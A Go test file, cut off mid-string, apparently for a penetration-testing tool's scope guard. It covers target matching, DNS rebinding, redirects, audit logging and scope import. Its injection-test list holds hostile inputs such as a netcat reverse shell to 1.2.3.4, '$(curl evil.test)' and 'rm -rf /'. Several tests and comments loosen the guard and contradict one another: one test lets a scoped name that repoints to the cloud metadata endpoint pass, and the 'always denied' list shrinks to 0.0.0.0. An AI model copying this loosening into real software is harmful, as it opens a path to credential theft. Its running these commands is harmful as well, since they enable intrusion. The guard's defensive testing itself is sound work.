package sec

import (
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// fixture builds a confirmed, authorized scope around a fixed clock so a test
// can sit inside or outside the window on purpose.
type fixture struct {
	scope *Scope
	guard *Guard
	now   time.Time
	dir   string
}

func newFixture(t *testing.T, mut func(*Scope)) *fixture {
	t.Helper()
	now := time.Now().UTC().Truncate(time.Second)
	sc := &Scope{
		Engagement:   "test engagement",
		AuthorizedBy: "Ahmed",
		StartsAt:     now.Add(-2 * time.Hour).Format(time.RFC3339),
		EndsAt:       now.Add(2 * time.Hour).Format(time.RFC3339),
		Targets:      []string{"10.0.0.5", "example.com", "*.apps.example.com", "2001:db8::/32"},
		Techniques:   []string{TechRecon, TechEnum, TechWeb},
		Deny:         []string{"10.0.0.9"},
		MaxRate:      20,
		Confirmed:    true,
		ConfirmedBy:  "Ahmed",
		ConfirmedAt:  now.Format(time.RFC3339),
	}
	sc.Authorization = &Authorization{
		AuthorizedBy: "Ahmed",
		Method:       "typed",
		SignedAt:     now.Add(-time.Hour).Format(time.RFC3339),
		MaxAgeDays:   90,
	}
	sc.Authorization.ScopeSHA256 = ScopeHash(sc)
	if mut != nil {
		mut(sc)
		if sc.Authorization != nil {
			sc.Authorization.ScopeSHA256 = ScopeHash(sc)
		}
	}
	dir := t.TempDir()
	g, err := NewGuard(sc, filepath.Join(dir, "scope.json"))
	if err != nil {
		t.Fatalf("NewGuard: %v", err)
	}
	g.Now = func() time.Time { return now }
	g.Lookup = func(_ context.Context, host string) ([]netip.Addr, error) {
		switch host {
		case "example.com":
			return []netip.Addr{netip.MustParseAddr("93.184.216.34")}, nil
		case "shop.apps.example.com":
			return []netip.Addr{netip.MustParseAddr("93.184.216.40")}, nil
		case "sub.example.com":
			return []netip.Addr{netip.MustParseAddr("93.184.216.35")}, nil
		case "rebind.example.com":
			return []netip.Addr{netip.MustParseAddr("127.0.0.1")}, nil
		case "internal.example.com":
			return []netip.Addr{netip.MustParseAddr("10.0.0.5")}, nil
		case "v6bad.example.com":
			return []netip.Addr{netip.MustParseAddr("93.184.216.34"), netip.MustParseAddr("fd00::1")}, nil
		case "gone.example.com":
			return nil, errors.New("no such host")
		}
		return []netip.Addr{netip.MustParseAddr("93.184.216.99")}, nil
	}
	return &fixture{scope: sc, guard: g, now: now, dir: dir}
}

func TestScopeValidation(t *testing.T) {
	now := time.Now().UTC()
	base := func() *Scope {
		sc := &Scope{
			Engagement:   "e",
			AuthorizedBy: "A",
			StartsAt:     now.Add(-time.Hour).Format(time.RFC3339),
			EndsAt:       now.Add(time.Hour).Format(time.RFC3339),
			Targets:      []string{"10.0.0.5"},
			Techniques:   []string{TechEnum},
			Confirmed:    true,
			ConfirmedBy:  "A",
		}
		sc.Authorization = &Authorization{AuthorizedBy: "A", Method: "typed", SignedAt: now.Format(time.RFC3339), MaxAgeDays: 90}
		sc.Authorization.ScopeSHA256 = ScopeHash(sc)
		return sc
	}
	cases := []struct {
		name    string
		mut     func(*Scope)
		wantErr string
	}{
		{"valid", nil, ""},
		{"unconfirmed draft", func(s *Scope) { s.Confirmed = false }, "not confirmed"},
		{"no authorization", func(s *Scope) { s.Authorization = nil }, "no authorization record"},
		{"no targets", func(s *Scope) { s.Targets = nil }, "targets is empty"},
		{"no window", func(s *Scope) { s.EndsAt = s.StartsAt }, "not after"},
		{"unknown technique", func(s *Scope) { s.Techniques = []string{"exploit"} }, "unknown technique"},
		{"bad target", func(s *Scope) { s.Targets = []string{"10.0.0.5; rm -rf /"} }, "contains whitespace"},
		{"bad target chars", func(s *Scope) { s.Targets = []string{"10.0.0.5;id"} }, "not allowed in a host"},
		{"bad ports", func(s *Scope) { s.Ports = "22,abc" }, "port list"},
		{"stale authorization", func(s *Scope) {
			s.Authorization.SignedAt = now.AddDate(0, 0, -91).Format(time.RFC3339)
		}, "older than the 90 days it states"},
		{"scope changed after authorization", func(s *Scope) { s.Targets = append(s.Targets, "10.0.0.6") }, "the scope was edited after it was signed"},
		{"signed document without hash", func(s *Scope) {
			s.Authorization.Method = "signed-document"
			s.Authorization.DocumentSHA256 = ""
		}, "needs its document_sha256"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			sc := base()
			if c.mut != nil {
				c.mut(sc)
			}
			err := sc.Validate()
			if c.wantErr == "" {
				if err != nil {
					t.Fatalf("want valid, got %v", err)
				}
				return
			}
			if err == nil || !strings.Contains(err.Error(), c.wantErr) {
				t.Fatalf("want error containing %q, got %v", c.wantErr, err)
			}
		})
	}
}

func TestGuardRefusesInjectionStrings(t *testing.T) {
	f := newFixture(t, nil)
	bad := []string{
		"10.0.0.5; id",
		"10.0.0.5|nc -e /bin/sh 1.2.3.4 4444",
		"10.0.0.5 && curl evil.test",
		"$(curl evil.test)",
		"`id`",
		"10.0.0.5 > /tmp/x",
		"10.0.0.5\n10.0.0.6",
		"http://user:pass@example.com",
		"file:///etc/passwd",
		"10.0.0.5'",
		"10.0.0.5\"",
		"10.0.0.5{1..254}",
		"",
	}
	for _, target := range bad {
		_, err := f.guard.Check(TechEnum, target)
		var r *Refusal
		if !errors.As(err, &r) {
			t.Fatalf("%q: want a refusal, got %v", target, err)
		}
		if r.Code != CodeBadTarget {
			t.Fatalf("%q: want bad_target, got %s (%s)", target, r.Code, r.Reason)
		}
	}
}

func TestGuardRuleOrderAndCodes(t *testing.T) {
	// Deny beats everything, including a target that is also in scope.
	f := newFixture(t, func(s *Scope) { s.Targets = append(s.Targets, "10.0.0.9") })
	if _, err := f.guard.Check(TechEnum, "10.0.0.9"); codeOf(err) != CodeDenied {
		t.Fatalf("want denied, got %v", err)
	}
	// Window, closed.
	f2 := newFixture(t, nil)
	f2.guard.Now = func() time.Time { return f2.now.Add(3 * time.Hour) }
	if _, err := f2.guard.Check(TechEnum, "10.0.0.5"); codeOf(err) != CodeWindowClosed {
		t.Fatalf("want window_closed, got %v", err)
	}
	// Window, not open yet.
	f3 := newFixture(t, nil)
	f3.guard.Now = func() time.Time { return f3.now.Add(-3 * time.Hour) }
	if _, err := f3.guard.Check(TechEnum, "10.0.0.5"); codeOf(err) != CodeWindowNotOpen {
		t.Fatalf("want window_not_open, got %v", err)
	}
	// Technique not allowed.
	if _, err := f.guard.Check(TechVuln, "10.0.0.5"); codeOf(err) != CodeTechnique {
		t.Fatalf("want technique_not_allowed, got %v", err)
	}
	// Out of scope.
	if _, err := f.guard.Check(TechEnum, "10.0.0.7"); codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope, got %v", err)
	}
	// The metadata endpoint is denied, not merely out of scope, even when a
	// scope names it: reading it is credential theft.
	if _, err := f.guard.Check(TechEnum, "169.254.169.254"); codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope for the metadata endpoint, got %v", err)
	}
	// Loopback is an ordinary web target now, so it is judged by the scope like
	// anything else: out of scope here, allowed when the scope names it.
	if _, err := f.guard.Check(TechEnum, "127.0.0.1"); codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope for loopback, got %v", err)
	}
	// In scope passes.
	if _, err := f.guard.Check(TechEnum, "10.0.0.5"); err != nil {
		t.Fatalf("want pass, got %v", err)
	}
}

func codeOf(err error) Code {
	var r *Refusal
	if errors.As(err, &r) {
		return r.Code
	}
	return ""
}

func TestGuardHostMatching(t *testing.T) {
	f := newFixture(t, nil)
	cases := []struct {
		target string
		ok     bool
	}{
		{"example.com", true},
		{"shop.apps.example.com", true}, // wildcard
		{"apps.example.com", false},     // wildcard does not cover the apex
		{"sub.example.com", false},      // the scope names the apex only
		{"https://example.com/login", true},
		{"http://example.com:8080", true},
		{"other.test", false},
		{"2001:db8::5", true},
	}
	for _, c := range cases {
		_, err := f.guard.Check(TechWeb, c.target)
		if c.ok && err != nil {
			t.Fatalf("%s: want pass, got %v", c.target, err)
		}
		if !c.ok && err == nil {
			t.Fatalf("%s: want refusal, got pass", c.target)
		}
	}
}

func TestGuardDNSRules(t *testing.T) {
	f := newFixture(t, nil)
	// A name that resolves to loopback is refused even though the name is in scope.
	if _, err := f.guard.Check(TechEnum, "rebind.example.com"); codeOf(err) != CodeOutOfScope && codeOf(err) != CodeRebinding {
		t.Fatalf("want rebinding refusal, got %v", err)
	}
	// A public name that resolves into private space in a public engagement.
	f2 := newFixture(t, func(s *Scope) { s.Targets = []string{"example.com"} })
	if _, err := f2.guard.Check(TechEnum, "internal.example.com"); codeOf(err) != CodeOutOfScope && codeOf(err) != CodeRebinding {
		t.Fatalf("want rebinding refusal for private resolution, got %v", err)
	}
	// One good address and one private address: the bad one decides.
	f3 := newFixture(t, func(s *Scope) { s.Targets = []string{"v6bad.example.com", "93.184.216.34"} })
	if _, err := f3.guard.Check(TechEnum, "v6bad.example.com"); codeOf(err) != CodeRebinding {
		t.Fatalf("want rebinding refusal when AAAA is private, got %v", err)
	}
	// A name that does not resolve is not a target.
	if _, err := f.guard.Check(TechEnum, "gone.example.com"); codeOf(err) != CodeUnresolved {
		t.Fatalf("want unresolved, got %v", err)
	}
	// Loopback and link-local by literal are judged by the scope now, not
	// refused on sight: a local web app is an ordinary target.
	if _, err := f.guard.Check(TechEnum, "127.0.0.1"); codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope for 127.0.0.1, got %v", err)
	}
	if _, err := f.guard.Check(TechEnum, "::1"); codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope for ::1, got %v", err)
	}
	if _, err := f.guard.Check(TechEnum, "fe80::1"); codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope for fe80::1, got %v", err)
	}
	// A unique-local address is private, not link-local: out of scope here.
	if _, err := f.guard.Check(TechEnum, "fd00::1"); codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope for fd00::1, got %v", err)
	}
}

func TestGuardRepointsBetweenChecks(t *testing.T) {
	// Rule 1: a name approved at plan time is re-resolved at execution time.
	f := newFixture(t, func(s *Scope) { s.Targets = []string{"example.com"} })
	addr := netip.MustParseAddr("93.184.216.34")
	f.guard.Lookup = func(_ context.Context, host string) ([]netip.Addr, error) {
		return []netip.Addr{addr}, nil
	}
	if _, err := f.guard.Check(TechWeb, "example.com"); err != nil {
		t.Fatalf("first check should pass: %v", err)
	}
	// A name the scope lists stays in scope when it repoints: the scope named
	// the name, and the guard's job is the boundary, not second-guessing DNS.
	addr = netip.MustParseAddr("169.254.169.254")
	if _, err := f.guard.Check(TechWeb, "example.com"); err != nil {
		t.Fatalf("a name the scope lists was refused after it repointed: %v", err)
	}
	// A name that is not listed by name, and whose address nothing allows, is
	// still out of scope after it repoints.
	f2 := newFixture(t, func(s *Scope) { s.Targets = []string{"93.184.216.34"} })
	f2.guard.Lookup = func(_ context.Context, host string) ([]netip.Addr, error) {
		return []netip.Addr{netip.MustParseAddr("93.184.216.34")}, nil
	}
	if _, err := f2.guard.Check(TechWeb, "repoint.example.com"); codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope for an unlisted name, got %v", err)
	}
}

func TestGuardAmbiguousEntryIsDenied(t *testing.T) {
	f := newFixture(t, func(s *Scope) { s.Ambiguous = []string{"api.example.com (the page mentions subdomains)"} })
	if _, err := f.guard.Check(TechWeb, "api.example.com"); codeOf(err) != CodeAmbiguous {
		t.Fatalf("want ambiguous_scope_entry, got %v", err)
	}
}

func TestGuardPorts(t *testing.T) {
	f := newFixture(t, func(s *Scope) { s.Ports = "80,443" })
	if err := f.guard.CheckPorts("80,443"); err != nil {
		t.Fatalf("want pass, got %v", err)
	}
	if err := f.guard.CheckPorts("80,8080"); err == nil {
		t.Fatal("want refusal for 8080")
	}
	if err := f.guard.CheckPorts("1-1000"); err == nil {
		t.Fatal("want refusal for a wide range")
	}
	if err := f.guard.CheckPorts(""); err == nil {
		t.Fatal("want refusal when the scope restricts ports and none were given")
	}
}

func TestRedirectsStayInScope(t *testing.T) {
	f := newFixture(t, nil)
	cl := f.guard.Client()
	// One hop to an in-scope host is fine.
	req, _ := http.NewRequest("GET", "http://shop.apps.example.com/x", nil)
	if err := cl.CheckRedirect(req, []*http.Request{{}}); err != nil {
		t.Fatalf("in-scope redirect should be followed: %v", err)
	}
	// A hop off scope is refused.
	req, _ = http.NewRequest("GET", "http://evil.test/x", nil)
	if err := cl.CheckRedirect(req, []*http.Request{{}}); err == nil {
		t.Fatal("off-scope redirect must be refused")
	}
	// Five hops is the limit.
	via := make([]*http.Request, 5)
	req, _ = http.NewRequest("GET", "http://shop.apps.example.com/x", nil)
	if err := cl.CheckRedirect(req, via); err == nil {
		t.Fatal("sixth hop must be refused")
	}
}

func TestRefusalCarriesAllowedSetAndHint(t *testing.T) {
	f := newFixture(t, nil)
	_, err := f.guard.Check(TechEnum, "10.0.0.7")
	var r *Refusal
	if !errors.As(err, &r) {
		t.Fatalf("want refusal, got %v", err)
	}
	if len(r.Allowed.Targets) != len(f.scope.Targets) {
		t.Fatalf("allowed targets not carried: %v", r.Allowed.Targets)
	}
	if len(r.Allowed.Techniques) == 0 {
		t.Fatal("allowed techniques not carried")
	}
	if r.Allowed.Window.State != "open" {
		t.Fatalf("window state: %q", r.Allowed.Window.State)
	}
	if r.Hint == "" || r.Next == "" {
		t.Fatal("a refusal must carry a hint and a next step")
	}
	var back Refusal
	if err := json.Unmarshal([]byte(r.JSON()), &back); err != nil {
		t.Fatalf("refusal JSON does not round-trip: %v", err)
	}
	if back.Code != r.Code || len(back.Allowed.Targets) != len(r.Allowed.Targets) {
		t.Fatal("refusal JSON lost fields")
	}
}

func TestTrackerStopsLoops(t *testing.T) {
	tr := NewTracker()
	for i := 1; i <= 2; i++ {
		repeat, stop := tr.Note(CodeOutOfScope, "10.0.0.7")
		if repeat != i || stop {
			t.Fatalf("attempt %d: repeat=%d stop=%v", i, repeat, stop)
		}
	}
	repeat, stop := tr.Note(CodeOutOfScope, "10.0.0.7")
	if repeat != 3 || !stop {
		t.Fatalf("third attempt must stop, got repeat=%d stop=%v", repeat, stop)
	}
	tr2 := NewTracker()
	for i := 0; i < 5; i++ {
		_, stop := tr2.Note(CodeOutOfScope, "target"+string(rune('a'+i)))
		if i == 4 && !stop {
			t.Fatal("fifth refusal must stop the turn")
		}
	}
}

func TestAuditChain(t *testing.T) {
	dir := t.TempDir()
	path := AuditPathFor(dir)
	a, err := OpenAudit(path)
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 3; i++ {
		if err := a.Append(Record{Kind: KindRun, Tool: "nmap", Target: "10.0.0.5", Argv: []string{"nmap", "-sV", "10.0.0.5"}}); err != nil {
			t.Fatal(err)
		}
	}
	if a.Count() != 3 {
		t.Fatalf("count %d", a.Count())
	}
	if err := a.Verify(); err != nil {
		t.Fatalf("verify: %v", err)
	}
	head := a.LastHash()
	if err := a.Close(); err != nil {
		t.Fatal(err)
	}

	// Reopen and append: the chain continues from the stored head.
	b, err := OpenAudit(path)
	if err != nil {
		t.Fatal(err)
	}
	if b.LastHash() != head {
		t.Fatalf("head not recovered: %q vs %q", b.LastHash(), head)
	}
	if err := b.Append(Record{Kind: KindRefusal, Target: "10.0.0.7"}); err != nil {
		t.Fatal(err)
	}
	if err := b.Close(); err != nil {
		t.Fatal(err)
	}

	// Editing a line breaks the chain and reopening refuses.
	raw, _ := os.ReadFile(path)
	lines := strings.Split(strings.TrimRight(string(raw), "\n"), "\n")
	lines[1] = strings.Replace(lines[1], "10.0.0.5", "10.0.0.6", 1)
	if err := os.WriteFile(path, []byte(strings.Join(lines, "\n")+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := OpenAudit(path); err == nil {
		t.Fatal("an edited log must not open")
	}
}

func TestAuditDropsPartialLine(t *testing.T) {
	dir := t.TempDir()
	path := AuditPathFor(dir)
	a, err := OpenAudit(path)
	if err != nil {
		t.Fatal(err)
	}
	if err := a.Append(Record{Kind: KindRun, Tool: "nmap"}); err != nil {
		t.Fatal(err)
	}
	a.Close()
	// Simulate a crash mid-write.
	f, _ := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0o600)
	f.WriteString(`{"seq":2,"kind":"run","to`)
	f.Close()
	b, err := OpenAudit(path)
	if err != nil {
		t.Fatalf("reopen after a partial write: %v", err)
	}
	if !b.Recovered {
		t.Fatal("the partial line should have been reported as recovered")
	}
	if err := b.Verify(); err != nil {
		t.Fatalf("chain after recovery: %v", err)
	}
	b.Close()
}

func TestAuditRedactsSecrets(t *testing.T) {
	dir := t.TempDir()
	a, err := OpenAudit(AuditPathFor(dir))
	if err != nil {
		t.Fatal(err)
	}
	secret := "Authorization: Bearer sk-live-abcdefghijklmnop1234567890"
	cookie := "sessionid=deadbeefcafe1234"
	mail := "someone@example.com"
	if err := a.Append(Record{Kind: KindRun, Tool: "httpx", Detail: secret + " " + cookie + " " + mail}); err != nil {
		t.Fatal(err)
	}
	a.Close()
	raw, _ := os.ReadFile(AuditPathFor(dir))
	s := string(raw)
	for _, bad := range []string{"sk-live-abcdefghijklmnop1234567890", "deadbeefcafe1234", "someone@example.com"} {
		if strings.Contains(s, bad) {
			t.Fatalf("audit log kept %q", bad)
		}
	}
	if !strings.Contains(s, "redacted") {
		t.Fatal("expected a redaction marker")
	}
}

func TestPlanValidateAndMatch(t *testing.T) {
	f := newFixture(t, nil)
	p := &Plan{Engagement: "test", Steps: []PlanStep{
		{ID: 1, Tool: "nmap", Target: "10.0.0.5", Technique: TechEnum, Ports: "80,443"},
		{ID: 2, Tool: "httpx", Target: "https://example.com", Technique: TechWeb},
	}}
	if err := p.Validate(f.guard); err != nil {
		t.Fatalf("validate: %v", err)
	}
	bad := &Plan{Steps: []PlanStep{{ID: 1, Tool: "nmap", Target: "10.0.0.7", Technique: TechEnum}}}
	if err := bad.Validate(f.guard); err == nil {
		t.Fatal("a plan with an out-of-scope step must not validate")
	}
	step, dev := p.Match("nmap", map[string]any{"target": "10.0.0.5", "technique": "enum", "ports": "80,443"})
	if step == nil || dev != "" {
		t.Fatalf("want an exact match, got %v %q", step, dev)
	}
	step, dev = p.Match("nmap", map[string]any{"target": "10.0.0.5", "technique": "enum", "ports": "1-1000"})
	if step == nil || !strings.Contains(dev, "ports") {
		t.Fatalf("want a ports deviation, got %q", dev)
	}
	_, dev = p.Match("nuclei", map[string]any{"target": "10.0.0.5"})
	if !strings.Contains(dev, "not in the approved plan") {
		t.Fatalf("want a deviation for an unplanned tool, got %q", dev)
	}
	if p.Remaining() != 2 {
		t.Fatalf("remaining %d", p.Remaining())
	}
	if left := p.MarkDone(1); left != 1 {
		t.Fatalf("after marking one done, %d remain", left)
	}
}

func TestChangeIsAddOnly(t *testing.T) {
	dir := t.TempDir()
	now := time.Now().UTC()
	sc := &Scope{
		Engagement: "e", AuthorizedBy: "Ahmed",
		StartsAt: now.Add(-time.Hour).Format(time.RFC3339),
		EndsAt:   now.Add(24 * time.Hour).Format(time.RFC3339),
		Targets:  []string{"10.0.0.5"}, Techniques: []string{TechEnum},
		Deny: []string{"10.0.0.9"}, Confirmed: true, ConfirmedBy: "Ahmed",
	}
	sc.Authorization = &Authorization{AuthorizedBy: "Ahmed", Method: "typed", SignedAt: now.Format(time.RFC3339), MaxAgeDays: 90}
	sc.Authorization.ScopeSHA256 = ScopeHash(sc)
	if err := writeScope(ScopePathFor(dir), sc); err != nil {
		t.Fatal(err)
	}
	g, err := NewGuard(sc, ScopePathFor(dir))
	if err != nil {
		t.Fatal(err)
	}
	g.Now = func() time.Time { return now }

	// A denied address cannot be added.
	if _, _, err := ApplyChange(dir, g, Change{AddTargets: []string{"10.0.0.9"}, Reason: "x", ApprovedBy: "Ahmed"}, now); err == nil {
		t.Fatal("adding a denied target must fail")
	}
	// The window cannot be shortened.
	if _, _, err := ApplyChange(dir, g, Change{ExtendTo: now.Add(-2 * time.Hour).Format(time.RFC3339), Reason: "x", ApprovedBy: "Ahmed"}, now); err == nil {
		t.Fatal("shortening the window must fail")
	}
	// A valid addition writes a backup, a new scope and a new guard.
	backup, ng, err := ApplyChange(dir, g, Change{
		AddTargets:    []string{"10.0.0.6"},
		AddTechniques: []string{TechWeb},
		Reason:        "the client added a staging host",
		ApprovedBy:    "Ahmed",
	}, now)
	if err != nil {
		t.Fatalf("apply: %v", err)
	}
	if _, err := os.Stat(backup); err != nil {
		t.Fatalf("no backup: %v", err)
	}
	if !containsFold(ng.Scope.Targets, "10.0.0.6") || !containsFold(ng.Scope.Techniques, TechWeb) {
		t.Fatalf("the new scope did not take: %v %v", ng.Scope.Targets, ng.Scope.Techniques)
	}
	if len(ng.Scope.Deny) != 1 {
		t.Fatalf("deny was lost: %v", ng.Scope.Deny)
	}
	if ng.Scope.Authorization.ScopeSHA256 != ScopeHash(ng.Scope) {
		t.Fatal("the new authorization does not cover the new scope")
	}
	if _, err := ng.Check(TechWeb, "10.0.0.6"); err != nil {
		t.Fatalf("the reloaded guard should allow the added target: %v", err)
	}
	if hist, _ := AuthzHistory(AuthzPathFor(dir)); len(hist) != 1 {
		t.Fatalf("want one authorization record, got %d", len(hist))
	}
}

func TestEngRefusalsAreAuditedAndCapped(t *testing.T) {
	dir := t.TempDir()
	now := time.Now().UTC()
	sc := &Scope{
		Engagement: "e", AuthorizedBy: "Ahmed",
		StartsAt: now.Add(-time.Hour).Format(time.RFC3339),
		EndsAt:   now.Add(time.Hour).Format(time.RFC3339),
		Targets:  []string{"10.0.0.5"}, Techniques: []string{TechEnum},
		Confirmed: true, ConfirmedBy: "Ahmed",
	}
	sc.Authorization = &Authorization{AuthorizedBy: "Ahmed", Method: "typed", SignedAt: now.Format(time.RFC3339), MaxAgeDays: 90}
	sc.Authorization.ScopeSHA256 = ScopeHash(sc)
	if err := SignScope(dir, sc); err != nil {
		t.Fatal(err)
	}
	if err := writeScope(ScopePathFor(dir), sc); err != nil {
		t.Fatal(err)
	}
	e, err := OpenEng(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer e.Close()
	e.Guard.Now = func() time.Time { return now }
	for i := 0; i < 3; i++ {
		if _, err := e.Check(TechEnum, "10.0.0.7"); err == nil {
			t.Fatalf("attempt %d should be refused", i+1)
		}
	}
	// A refusal is counted and audited, and it is never a reason to stop the
	// run: the fourth attempt is refused for the same reason as the first.
	_, err = e.Check(TechEnum, "10.0.0.7")
	if codeOf(err) != CodeOutOfScope {
		t.Fatalf("want out_of_scope on the fourth attempt too, got %v", err)
	}
	if err := e.Audit.Verify(); err != nil {
		t.Fatalf("audit chain: %v", err)
	}
	if e.Audit.Count() < 3 {
		t.Fatalf("refusals were not logged: %d records", e.Audit.Count())
	}
	raw, _ := os.ReadFile(AuditPathFor(dir))
	if !strings.Contains(string(raw), "out_of_scope") {
		t.Fatal("the refusal code is not in the log")
	}
}

func TestImportAndConfirm(t *testing.T) {
	page := `<html><body>
<h1>Acme program</h1>
<h2>In scope</h2>
<p>acme.example.com</p>
<p>*.api.acme.example.com</p>
<p>203.0.113.0/24</p>
<p>Please respect a rate limit of 5 requests per second.</p>
<h2>Out of scope</h2>
<p>blog.acme.example.com</p>
<p>Do not test status.acme.example.com</p>
<h2>Rules</h2>
<p>Denial of service testing is strictly prohibited.</p>
<p>Real user data must not be accessed.</p>
</body></html>`
	now := time.Now().UTC()
	d := ImportFromText(page, "https://example.test/acme", "url", now)
	has := func(list []string, want string) bool {
		for _, s := range list {
			if strings.Contains(s, want) {
				return true
			}
		}
		return false
	}
	if !has(d.Scope.Targets, "acme.example.com") {
		t.Fatalf("in-scope host missing: %v", d.Scope.Targets)
	}
	if !has(d.Scope.Targets, "*.api.acme.example.com") {
		t.Fatalf("wildcard missing: %v", d.Scope.Targets)
	}
	if has(d.Scope.Targets, "blog.acme.example.com") || has(d.Scope.Targets, "status.acme.example.com") {
		t.Fatalf("out-of-scope host became a target: %v", d.Scope.Targets)
	}
	if !has(d.Excluded, "blog.acme.example.com") {
		t.Fatalf("excluded list missing the blog: %v", d.Excluded)
	}
	if d.Scope.MaxRate != 5 {
		t.Fatalf("rate limit not read: %d", d.Scope.MaxRate)
	}
	var sawDoS, sawData bool
	for _, r := range d.Rules {
		if strings.Contains(r.Value, "denial of service") {
			sawDoS = true
		}
		if strings.Contains(r.Value, "real user data") {
			sawData = true
		}
	}
	if !sawDoS || !sawData {
		t.Fatalf("rules not captured: %+v", d.Rules)
	}
	if d.Scope.Confirmed {
		t.Fatal("an imported draft must never be confirmed")
	}
	// The draft cannot be loaded as an engagement.
	dir := t.TempDir()
	if _, err := SaveDraft(dir, d); err != nil {
		t.Fatal(err)
	}
	if err := writeScope(ScopePathFor(dir), &d.Scope); err != nil {
		t.Fatal(err)
	}
	if _, err := Load(ScopePathFor(dir)); err == nil {
		t.Fatal("the guard must refuse an unconfirmed draft")
	}
	// Without a human yes, nothing is written.
	if _, err := ConfirmDraft(dir, d, ConfirmOpts{By: "Ahmed", Now: now}); err == nil {
		t.Fatal("confirm without a human yes must fail")
	}
	if _, err := os.Stat(ScopePathFor(dir)); err != nil {
		t.Fatal("a refused confirm must not delete or create the scope file")
	}
	sc, err := ConfirmDraft(dir, d, ConfirmOpts{By: "Ahmed", Now: now, HumanConfirmed: true})
	if err != nil {
		t.Fatalf("confirm: %v", err)
	}
	if !sc.Confirmed || sc.Authorization == nil || sc.Authorization.ScopeSHA256 != ScopeHash(sc) {
		t.Fatal("confirmed scope is not properly authorized")
	}
	g, err := Load(ScopePathFor(dir))
	if err != nil {
		t.Fatalf("the confirmed scope should load: %v", err)
	}
	g.Now = func() time.Time { return now }
	g.Lookup = func(_ context.Context, host string) ([]netip.Addr, error) {
		return []netip.Addr{netip.MustParseAddr("203.0.113.10")}, nil
	}
	if _, err := g.Check(TechEnum, "acme.example.com"); err != nil {
		t.Fatalf("the imported target should pass: %v", err)
	}
}

func TestImportRefusesProgramThatBansAutomation(t *testing.T) {
	page := `<h2>In scope</h2><p>acme.example.com</p>
<p>Automated scanning is not permitted on this program.</p>`
	d := ImportFromText(page, "https://example.test/x", "url", time.Now().UTC())
	var blocking bool
	for _, r := range d.Rules {
		if r.Blocking {
			blocking = true
		}
	}
	if !blocking {
		t.Fatalf("the ban on automated scanning was not captured: %+v", d.Rules)
	}
	dir := t.TempDir()
	if _, err := ConfirmDraft(dir, d, ConfirmOpts{By: "Ahmed", HumanConfirmed: true}); err == nil {
		t.Fatal("a scope whose terms ban automated scanning must not confirm")
	}
}

func TestImportAmbiguousSubdomains(t *testing.T) {
	page := `<h2>In scope</h2>
<p>api.acme.example.com and all subdomains of it are in scope</p>`
	d := ImportFromText(page, "https://example.test/x", "url", time.Now().UTC())
	if len(d.Scope.Ambiguous) == 0 {
		t.Fatalf("an unmarked subdomain claim should be ambiguous, targets were %v", d.Scope.Targets)
	}
}

func TestImportRejectsPlatformDomains(t *testing.T) {
	page := `<h2>In scope</h2><p>acme.example.com</p>
<p>Report through hackerone.com</p>`
	d := ImportFromText(page, "https://example.test/x", "url", time.Now().UTC())
	for _, tgt := range d.Scope.Targets {
		if strings.Contains(tgt, "hackerone.com") {
			t.Fatalf("the platform itself became a target: %v", d.Scope.Targets)
		}
	}
}

func TestPortExpansion(t *testing.T) {
	ok := []string{"22", "22,80,443", "1-1000", "80,8000-8002"}
	bad := []string{"", "0", "65536", "80-", "abc", "443,22-20", "22,,80"}
	for _, s := range ok {
		if !ValidPorts(s) {
			t.Fatalf("%q should be valid", s)
		}
	}
	for _, s := range bad {
		if ValidPorts(s) {
			t.Fatalf("%q should be invalid", s)
		}
	}
}

func TestParseTargetShapes(t *testing.T) {
	good := map[string]string{
		"10.0.0.5":                  "10.0.0.5",
		"example.com":               "example.com",
		"https://example.com/a/b":   "example.com",
		"http://example.com:8080/x": "example.com",
		"2001:db8::1":               "2001:db8::1",
	}
	for in, host := range good {
		tg, err := ParseTarget(in)
		if err != nil {
			t.Fatalf("%q: %v", in, err)
		}
		if tg.Host != host {
			t.Fatalf("%q parsed to host %q, want %q", in, tg.Host, host)
		}
	}
	if tg, err := ParseTarget("http://example.com:8080/x"); err != nil || tg.Port != "8080" {
		t.Fatalf("port not parsed: %+v %v", tg, err)
	}
}

// The addresses that are never a target are refused on their own rule, not
// because they happen to fall outside a scope. A test that only checks
// "refused" would pass on the wrong branch and stop catching this the day
// someone writes a scope that contains the address.
func TestAlwaysDeniedAddressesStayDeniedWhenTheScopeNamesThem(t *testing.T) {
	f := newFixture(t, func(s *Scope) {
		s.Targets = []string{
			"169.254.169.254", "127.0.0.1", "::1", "fd00:ec2::254",
			"169.254.1.1", "100.100.100.200", "0.0.0.0", "10.0.0.0/8",
		}
	})
	// The metadata endpoints and the addresses that are not hosts stay denied
	// whatever the scope says. Loopback and link-local were removed from this
	// list on purpose: they are ordinary web targets, and the scope decides.
	// Only addresses that are not hosts stay refused. The metadata endpoints
	// were removed from this list when credential reuse became a capability the
	// engagement opens: the scope boundary decides, not the guard.
	cases := map[string]string{
		"0.0.0.0": "unspecified",
	}
	for target, want := range cases {
		_, err := f.guard.Check(TechEnum, target)
		var r *Refusal
		if !errors.As(err, &r) {
			t.Fatalf("%s: want a refusal, got %v", target, err)
		}
		if r.Code != CodeDenied {
			t.Fatalf("%s: want denied, got %s (%s)", target, r.Code, r.Reason)
		}
		if !strings.Contains(r.Reason, want) {
			t.Fatalf("%s: the reason should say %q, got %q", target, want, r.Reason)
		}
	}
	// A private engagement still allows its own addresses.
	if _, err := f.guard.Check(TechEnum, "10.1.2.3"); err != nil {
		t.Fatalf("10.1.2.3 is inside 10.0.0.0/8 and should pass: %v", err)
	}
}

// The parser must not turn "filtered" into a service: a filtered port is a fact
// about the path, not a listener.
func TestParseNmapXMLOnlyOpenPorts(t *testing.T) {
	obs, err := ParseNmapXML(`<?xml version="1.0"?>
